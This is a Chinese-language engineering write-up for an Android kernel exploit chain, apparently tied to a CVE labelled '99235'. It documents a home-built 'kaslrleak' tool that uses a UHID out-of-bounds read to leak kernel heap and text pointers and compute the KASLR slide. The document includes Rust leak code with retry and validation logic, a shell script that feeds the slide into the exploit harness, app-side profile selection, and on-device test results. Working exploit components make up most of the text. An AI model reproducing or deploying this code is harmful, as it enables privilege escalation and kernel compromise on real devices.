# 自建 kaslrleak：从 UHID 泄漏里算 KASLR slide

> 99235 引擎自带的 `auto` 路径在本机 `kptr_restrict=2` 下走不通，真正撑起 99235 开箱即用的是本文这套 `kaslrleak`。它与 99235 写原语完全解耦：只负责回答"内核基址偏移是多少"，不碰 exploit 的写阶段。

## 0. 为什么必须自建

Android user build 上 `/proc/kallsyms` 是 0400 且 `kptr_restrict=2`，普通 shell（甚至 root）读到的地址全是 0。99235 的 7 个 profile 键全是「链接期绝对地址」，必须加上 KASLR slide 才是运行时地址。拿不到 slide，五笔写全部打空。

获取 slide 的三条路在本机的可行性：

| 路径 | 实现 | 本机 (kptr_restrict=2, 6.6.118) |
| --- | --- | --- |
| 直接读 kallsyms | 99235 `kallsyms_address()` | ❌ 全 0 |
| stacktrace 泄漏 | 99235 `leak_slide_from_stacktrace()` | ❌ 受 `release==RELEASE_TARGET` 约束，非 6.6.139 不启用 |
| **UHID 堆/文本指针泄漏** | **自建 kaslrleak（本文）** | ✅ 9.541 真机 `slide=0x13e5c00000` |

第三条就是自建路径。

## 1. 核心原理

Linux 的 uhid 字符设备在内核里维护一组指向内核 text 的函数指针（worker / workqueue 回调）和堆对象指针。通过 uhid 的 OOB/越界读取原语，可以把这些指针的低 32 位与高 32 位分两次读出来，拼成一个完整的内核地址：

```
heap = (hhi << 32) | hlo        // 内核堆对象地址
text = (thi << 32) | tlo        // 内核 text 里的函数指针（worker）
slide = text - worker_cfi_link  // 运行时 text − 链接期该函数地址
```

`worker_cfi_link` 是 profile 里给出的「链接期 worker 函数地址」。因为 arm64 上整个内核镜像按同一个 KASLR 偏移整体平移，任何内核 text 地址的差都是同一个 slide。得到 slide 后，所有 7 个 profile 键只要 `+= slide` 就是运行时地址。

**2MB 对齐校验**：arm64 的 KASLR 粒度是 2MB，所以合法 slide 必须满足 `(slide & 0x1f_ffff) == 0 && slide != 0`。这一条过滤掉绝大多数误读的垃圾值。同时校验 `heap` 和 `text` 必须是 canonical 内核地址（高 16 位 `0xffff`）。

## 2. 三处实现（均在 KASLR 定位引擎源码中）

自建 kaslrleak 嵌在 KASLR 定位引擎的三层实现里，按需要取用：

**（a）`src/hidleak.rs` —— 早期独立函数**（L265）
```rust
pub fn leak_slide() -> Option<(u64, u64, u64)> {
    let hlo = leak_one(1096) as u64;   // heap 低 32 位
    let hhi = leak_one(1097) as u64;   // heap 高 32 位
    let tlo = leak_one(2288) as u64;   // text 低 32 位
    let thi = leak_one(2289) as u64;   // text 高 32 位
    let heap = (hhi << 32) | hlo;
    let text = (thi << 32) | tlo;
    if !check_ptr(heap) || !check_ptr(text) { return None; }
    let slide = text.wrapping_sub(LINKED_UHID_ADD_WORKER);
    if slide % 0x20_0000 != 0 { return None; }
    Some((slide, heap, text))
}
pub fn kaslrleak() { /* 打印 uid / heap / text / slide / core_pattern.mode */ }
```
这里用固定的偏移索引 1096/1097/2288/2289 和常量 `LINKED_UHID_ADD_WORKER`，是最早的硬编码版本。

**（b）`src/leak.rs::kaslr_slide(link)` —— 现行 profile 驱动版**（L1681）
把"读哪几个偏移"改成由 profile 决定，跨内核版本可用：

```rust
pub fn kaslr_slide(link: u64) -> io::Result<(u64, u64, u64)> {
    let prof = crate::profile::get();
    let wq = prof.uhid_waitq_off;          // wait_queue_head（head.next，BTF base +8）
    let base = prof.uhid_read_base_off;
    let wq_idx = ((wq - base) / 4) as u16;
    let worker_idx = ((prof.uhid_worker_off + 0x18 - base) / 4) as u16;
    let indices = vec![wq_idx, wq_idx+1, worker_idx, worker_idx+1];
    for _ in 0..8 {                        // 最多 8 次重试，抗竞态
        let mut a = probe_multi(&indices)?;
        let hlo = multi_read_word_checked(&mut a, rid(wq_idx)?, hb_id, ...)?;
        let hhi = multi_read_word_checked(&mut a, rid(wq_idx+1)?, hb_id, ...)?;
        let tlo = multi_read_word_checked(&mut a, rid(worker_idx)?, hb_id, ...)?;
        let thi = multi_read_word_checked(&mut a, rid(worker_idx+1)?, hb_id, ...)?;
        let heap = ((hhi as u64)<<32) | hlo as u64;
        let text = ((thi as u64)<<32) | tlo as u64;
        let u = heap - wq;
        let slide = text - link;
        let heap_ok  = (heap>>48)==0xffff && (heap&0xfff)==(wq&0xfff) && (u&0xfff)==0;
        let text_ok  = canonical_text(text);
        let slide_ok = (slide & 0x1f_ffff)==0 && slide != 0;
        if heap_ok && text_ok && slide_ok { return Ok((slide, u, text)); }
        ...
    }
}
```

关键改动点：
- **profile 驱动索引**：6.18 的 `uhid_waitq_off=0x1170, worker=0x23F0`，6.6 的是 `0x1178, worker=0x2400`，差异由 profile 提供，不再硬编码；
- **多重读校验** `multi_read_word_checked` + 8 次重试：uhid 竞态下单次读可能拿到旧值，重试直到三项校验同时通过；
- **三项校验**：heap 页内偏移对齐 waitq、text canonical、slide 2MB 对齐。

**（c）`src/main.rs::kaslrleak` 子命令**（L1092）：把 `(b)` 暴露为命令行入口
```rust
Some("kaslrleak") => match leak::kaslr_slide(profile::get().worker_cfi_link) {
    Ok((slide, uhid_base, worker)) => {
        println!("[kaslrleak] worker=0x{worker:016x} uhid=0x{uhid_base:016x}");
        println!("[kaslrleak] slide=0x{slide:x} OK (2MB aligned)");
    }
    Err(e) => println!("[kaslrleak] failed: {e}"),
}
```

**（d）`src/bin/kaslrleak.rs` —— 独立二进制**（历史，见第 4 节）：只 `#[path]` 引入 evdev/hid/uhid/trace/profile/leak 六个模块，单独 `cargo build --bin kaslrleak`，不含提权主体。注意 **9.546 已从 App 打包中移除**，原因见第 4 节。

## 3. 集成方式

99235 把完整 KASLR 定位引擎作为独立工具随包下发，由其 `kaslrleak` 子命令完成 uhid 泄漏。`payload/ek99235_chain.sh` 的逻辑：

```
D=/data/local/tmp/ek99235
EK=$D/EK-KASLR              # KASLR 定位引擎
EPROF=$D/kaslrleak.profile  # 含 worker_cfi_link 的 profile

# slide 来源优先级：
#   1) EK99235_SLIDE 手动覆盖
#   2) 完整引擎 kaslrleak 子命令（主路，失败重试 3 次）
#   3) auto（本机必失败，仅兜底留痕）
KOUT=$("$EK" --profile "$EPROF" kaslrleak 2>&1)
SLIDE=$(echo "$KOUT" | grep -o "slide=0x[0-9a-f]*" | head -1 | cut -d= -f2)
"$H" "$SLIDE" 400 > "$D/harness.log" 2>&1   # H = cve99235，cmd 模式
```

App 侧 `Ek99235.kt` 负责按 `uname -r` token 选 `kaslrleak.profile`：表内 token 直接取 `worker_cfi_link`，表外用 `EkSymsStore` 的本机符号表现场生成。这样即使遇到新内核，只要能标定出 worker 函数地址，kaslrleak 就能算出 slide，99235 的 7 键就全部可用。

## 4. 教训：独立工具为什么回退

9.543 曾把 kaslrleak 从完整引擎里拆成独立小二进制（`bin/kaslrleak.rs`），想减小体积。结果真机上失败：

- 独立构建改变了 LTO 布局，uhid 竞态的时序漂移；
- 泄漏读不出 `report 3`（worker/text 指针读到的不是预期槽位），三项校验不过；
- 9.546 删除独立工具，回退到**完整 KASLR 定位引擎的 kaslrleak 子命令**，9.541 真机 `slide=0x13e5c00000` 的组合重新可用。

结论：uhid 泄漏对编译布局敏感，不能为了省体积单独编译；必须用与提权链同一份、经过验证的完整二进制。

## 5. 与 99235 自带 `auto` 的分工

99235 引擎里另有一套 `kallsyms_address` → `derive_slide` → `leak_slide_from_stacktrace`（见 ADAPTATIONS 的 B1–B3）。它与自建 kaslrleak 是**互补关系**：

- `auto`：userdebug（kptr_restrict=0）直接读 kallsyms，或其 target release 上用 stacktrace 泄漏；无需额外二进制；
- 自建 kaslrleak：user build（本机情形），靠 uhid 泄漏，需要随包下发完整 KASLR 定位引擎 + kaslrleak.profile。

chain.sh 把 `auto` 放最后兜底，主路始终是可以真机验证的自建 kaslrleak。

## 6. 事实来源

- `src/hidleak.rs` L240–281（早期 leak_slide / kaslrleak）
- `src/leak.rs` L1681–1735（现行 kaslr_slide）
- `src/main.rs` L1092–1105（子命令）
- `src/bin/kaslrleak.rs`（独立版，9.546 已弃用）
- `payload/ek99235_chain.sh` L29–55（集成）、`payload/kotlin/Ek99235.kt` L18/26/74/110（profile 选取）
- 真机证据：`KSU-CHAIN.md` L336 / `REPORT.md` L5962（`slide=0x13e5c00000` shell 域实测）
